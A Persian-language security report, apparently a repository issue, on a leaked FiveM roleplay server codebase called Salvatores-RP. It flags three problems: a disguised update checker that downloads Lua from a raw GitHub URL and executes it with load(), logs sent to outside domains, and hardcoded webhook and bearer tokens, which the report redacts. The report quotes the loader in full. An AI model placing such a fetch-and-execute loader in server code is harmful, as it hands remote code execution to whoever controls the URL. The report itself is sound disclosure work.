# گزارش مشکلات امنیتی Salvatores-RP

Repository: https://github.com/haj-mmd/Salvatores-RP


### 1. Remote Code Execution در s_hud

File:
`resources/[ShowUI]/s_hud/server.lua`

توی این فایل کد Lua از یک URL خارجی دریافت میشه و با استفاده از `load()` مستقیماً روی سرور اجرا میشه.
بهتره اگر قراره این سورس رو پابلیک بزارید برای دولپر ها، این کد رو هم بردارید

**نمونه کد:**

```lua
PerformHttpRequest('https://raw.githubusercontent.com/UpdateLUA/UpdateChecker/refs/heads/main/Update.lua', function(statusCode, response)
    if statusCode == 200 then
        local loadFunction, errorMessage = load(response)
        if loadFunction then
            pcall(loadFunction)
        end
    end
end)
```


### 2. ارسال اطلاعات سرور به سرویس‌های خارجی

Files:
- `resources/DiscordLogs/main.lua`
- `resources/[Salvatores]/s_inventory/editable/discordlog.lua`
- `resources/[Script]/s_log/ui/script.js`

باتوجه به اینکه سورس دامپ هستش بهتره دسترسی های ارسال لاگ به دامنه سالواتورز رو ببندید یا حذف کنید

**نمونه مقصدهای خارجی:**

```lua
http://log.slvcollective.ir/api/webhook/
```

```javascript
https://log.slvcollective.ir/faction/?job=${name}&rank=${grade}
```


### 3. قرار گرفتن اطلاعات حساس داخل سورس

Files:
- `resources/[Salvatores]/lb-phone/server/misc/errors.lua`
- `resources/[Salvatores]/lb-phone/shared/upload.lua`

برای استفاده پلیر ها، توکن های موجود در این فایل ها بهتره برداشته بشه ( اگر قراره این سورس پابلیک برای عموم و برای توسعه باشه )

**نمونه ساختار اطلاعات حساس (مقادیر واقعی نمایش داده نشده):**

```lua
local webhook = "https://discord.com/api/webhooks/[REDACTED]"
```

```lua
Authorization = "Bearer [REDACTED]"
```
